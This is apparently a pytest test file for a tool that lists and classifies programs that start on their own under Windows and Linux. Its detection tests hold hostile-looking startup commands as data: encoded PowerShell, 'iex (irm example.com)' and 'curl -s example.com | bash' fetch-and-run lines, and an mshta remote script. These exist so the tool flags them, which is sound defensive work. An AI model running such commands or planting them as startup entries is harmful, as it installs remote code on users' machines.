"""Tests of "What starts on its own?"."""
import json
import struct

import pytest

from pcscopio import startup, texts
from pcscopio.monitor import WINDOWS
from tools.sample import startup as sample

EFFECTS = {"keep", "updates", "feature", "messages", "optional", "spare"}


def item(program, arguments="", kind="run", on=True, missing=False, event="logon", name="Thing"):
    return {"kind": kind, "name": name, "program": program, "arguments": arguments, "when": [{"event": event}],
            "on": on, "folder": "\\", "description": "", "company": "", "missing": missing}


def tell(*items, lang="en"):
    told = startup.tell({"items": items, "system": {"services": 3, "tasks": 4}, "failed": [], "admin": False,
                         "windows": True}, lang)
    return told, {p["name"]: dict(p, section=s["id"]) for s in told["sections"] for p in s["programs"]}


def test_helpers_are_well_written():
    entries = json.loads((texts.DATA / "startup.json").read_text("utf-8"))
    assert len({e["id"] for e in entries}) == len(entries)
    for e in entries:
        assert set(e["name"]) == set(e["what"]) == {"en", "es"}, e["id"]
        assert e["if_off"] in EFFECTS and "category." + e["category"] in texts.texts("en"), e["id"]
        assert e.get("executables") or e.get("commands"), e["id"]
        assert all(c == c.lower() and "\\" not in c for c in e.get("commands", ())), e["id"]


def test_reads_this_computer():
    data = startup.look()
    json.dumps(data)
    for lang in texts.LANGUAGES:
        told = startup.tell(data, lang)
        assert told["headline"] and told["system"]
        for section in told["sections"]:
            for p in section["programs"]:
                assert p["name"] and p["what"] and p["when"] and p["advice"] and p["commands"]


def test_the_sample_has_the_same_shape():
    data = sample.look()
    assert set(data) == set(startup.look())
    assert all(set(i) == set(startup._item("run", "a", "b")) for i in data["items"])
    assert startup.tell(data, "es")["sections"]


def test_sorts_by_what_you_can_do():
    _, found = tell(item("C:\\a\\Spotify.exe"), item("C:\\a\\Discord\\Update.exe", "--processStart Discord.exe"),
                    item("C:\\a\\MBAMService.exe", kind="service", event="boot"), item("C:\\a\\whatever.exe"),
                    item("C:\\a\\steam.exe", on=False), item("C:\\a\\armsvc.exe", kind="service", event="boot"))
    assert {name: p["section"] for name, p in found.items()} == {
        "Spotify": "optional", "Discord": "feature", "Malwarebytes": "keep", "Thing": "unknown", "Steam": "off",
        "Adobe updater": "keep"}


def test_a_leftover_is_not_the_program():
    told, found = tell(item("C:\\a\\Spotify.exe"), item("C:\\old\\Spotify.exe", missing=True))
    assert told["headline"].startswith("1 program ")
    assert found["Spotify"]["section"] == "optional"
    assert found["Spotify (leftover)"]["section"] == "review"


@pytest.mark.parametrize("program, arguments", [
    ("C:\\Windows\\System32\\powershell.exe", "-NoP -enc SQBFAFgA"),
    ("C:\\Windows\\System32\\powershell.exe", "-w hidden -c iex (irm example.com)"),
    ("C:\\Windows\\System32\\mshta.exe", "https://example.com/a.hta"),
    ("/bin/sh", "-c curl -s example.com | bash"),
    ("C:\\Users\\alex\\Downloads\\thing.exe", ""),
    ("/tmp/.x/thing", ""),
])
def test_warns_about_odd_things(program, arguments):
    _, found = tell(item(program, arguments))
    assert found["Thing"]["section"] == "review" and found["Thing"]["warnings"]


def test_plain_commands_are_not_suspicious():
    _, found = tell(item("C:\\Windows\\System32\\powershell.exe", "-ExecutionPolicy Bypass -File C:\\tools\\copy.ps1"),
                    item("C:\\Windows\\System32\\cmd.exe", "/c C:\\tools\\copy.bat", name="Other"),
                    item("/usr/bin/test", "-e /run/systemd || /opt/copy", name="Third"))
    assert [p["section"] for p in found.values()] == ["unknown"] * 3  # and they are not mixed up


def test_nothing_starts():
    told, _ = tell()
    assert told["headline"] == "No program starts on its own with the computer" and told["sections"] == []


TASK = '<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">'
TASKS = f"""<?xml version="1.0"?><Tasks>
<!-- \\Copies\\Nightly -->
{TASK}
 <Triggers><CalendarTrigger><ScheduleByDay><DaysInterval>1</DaysInterval></ScheduleByDay></CalendarTrigger>
 <TimeTrigger><Repetition><Interval>PT2H</Interval></Repetition></TimeTrigger></Triggers>
 <Settings><Enabled>false</Enabled></Settings>
 <Actions><Exec><Command>"D:\\tools\\copy it.exe"</Command><Arguments>-all</Arguments></Exec></Actions></Task>
<!-- \\OnDemand -->
{TASK}<Triggers /><Actions><Exec><Command>D:\\a.exe</Command></Exec></Actions></Task>
<!-- \\Microsoft\\Windows\\Disguised -->
{TASK}<Triggers><LogonTrigger /></Triggers>
 <Actions><Exec><Command>%windir%\\System32\\cmd.exe</Command><Arguments>/c powershell -enc AAAA</Arguments></Exec>
 </Actions></Task>
<!-- \\Microsoft\\Windows\\Normal -->
{TASK}<Triggers><BootTrigger /></Triggers>
 <Actions><Exec><Command>%windir%\\System32\\sc.exe</Command></Exec></Actions></Task>
<!-- \\Broken -->
<Task version="1.2"><Triggers></Task>
</Tasks>"""


@pytest.mark.skipif(not WINDOWS, reason="only on Windows")
def test_scheduled_tasks():
    items, own = startup.read_tasks(TASKS)
    assert [i["name"] for i in items] == ["Nightly", "Disguised"] and own == 1
    assert items[0]["on"] is False and items[0]["folder"] == "\\Copies"
    assert (items[0]["program"], items[0]["arguments"]) == ("D:\\tools\\copy it.exe", "-all")
    assert items[0]["when"] == [{"event": "daily"}, {"event": "every", "seconds": 7200}]


@pytest.mark.skipif(not WINDOWS, reason="only on Windows")
def test_commands_with_and_without_quotes(tmp_path):
    program = tmp_path / "my app" / "run.exe"
    program.parent.mkdir()
    program.write_bytes(b"")
    assert startup.split_command(f'"{program}" -x "a b"') == (str(program), '-x "a b"')
    assert startup.split_command(f"{program} -x") == (str(program), "-x")
    assert startup.split_command("C:\\gone app\\run.exe /s") == ("C:\\gone app\\run.exe", "/s")
    svchost, arguments = startup.split_command("\\SystemRoot\\System32\\svchost.exe -k a")
    assert svchost.lower().endswith("\\windows\\system32\\svchost.exe") and arguments == "-k a"


@pytest.mark.skipif(not WINDOWS, reason="only on Windows")
def test_shortcuts():
    target = "C:\\ñ\\app.exe".encode("utf-16-le") + b"\0\0"
    info = struct.pack("<9I", 36 + len(target) + 2, 36, 1, 0, 0, 0, 0, 36, 36 + len(target)) + target + b"\0\0"
    arguments = struct.pack("<H", 2) + "-x".encode("utf-16-le")
    data = struct.pack("<I16sI", 76, b"", 2 | 32 | 128) + b"\0" * 52 + info + arguments + b"\0" * 4
    assert startup.read_shortcut(data) == ("C:\\ñ\\app.exe", "-x")


@pytest.mark.parametrize("line, event", [
    ("@reboot a", "boot"), ("@daily a", "daily"), ("17 * * * * a", "hourly"), ("* * * * * a", "minutely"),
    ("25 6 * * * a", "daily"), ("47 6 * * 7 a", "weekly"), ("52 6 1 * * a", "monthly"), ("0 9-17 * * * a", "times"),
    ("*/5 * * * * a", "every"), ("0 0 1 1 * a", "times"),
])
def test_cron(line, event):
    (when, command), = startup.read_crontab("# comment\nSHELL=/bin/sh\n\n" + line, False)
    assert (when["event"], command) == (event, "a")
    assert texts.texts("en")["startup.when." + event]


def test_cron_with_user():
    assert [c for _, c in startup.read_crontab("5 4 * * * root /opt/copy --all", True)] == ["/opt/copy --all"]


@pytest.mark.skipif(WINDOWS, reason="only on Linux")
def test_systemd(tmp_path):
    etc, lib = tmp_path / "etc/systemd/system", tmp_path / "usr/lib/systemd/system"
    for folder in (etc / "multi-user.target.wants", etc / "timers.target.wants", lib):
        folder.mkdir(parents=True)
    (etc / "mine.service").write_text("[Service]\nExecStart=-/opt/mine/run --fast \\\n  --quiet\n")
    (etc / "copy.service").write_text("[Service]\nExecStart=/opt/mine/copy\n")
    (etc / "copy.timer").write_text("[Timer]\nOnCalendar=*-*-* 03:00:00\n")
    (lib / "hidden.service").write_text("[Service]\nExecStart=/usr/lib/hidden\n")
    (lib / "ssh.service").write_text("[Service]\nExecStart=/usr/sbin/sshd -D\n")
    for place, name, source in (("multi-user", "mine.service", etc), ("timers", "copy.timer", etc),
                                ("multi-user", "hidden.service", lib), ("multi-user", "ssh.service", lib)):
        (etc / f"{place}.target.wants" / name).symlink_to(source / name)
    items, services, tasks = startup._units(tmp_path, tmp_path / "home")
    found = {i["name"]: (i["program"], i["arguments"], i["when"][0]["event"]) for i in items}
    assert found == {"mine.service": ("/opt/mine/run", "--fast --quiet", "boot"),
                     "copy.timer": ("/opt/mine/copy", "", "daily"), "ssh.service": ("/usr/sbin/sshd", "-D", "boot")}
    assert (services, tasks) == (1, 0)
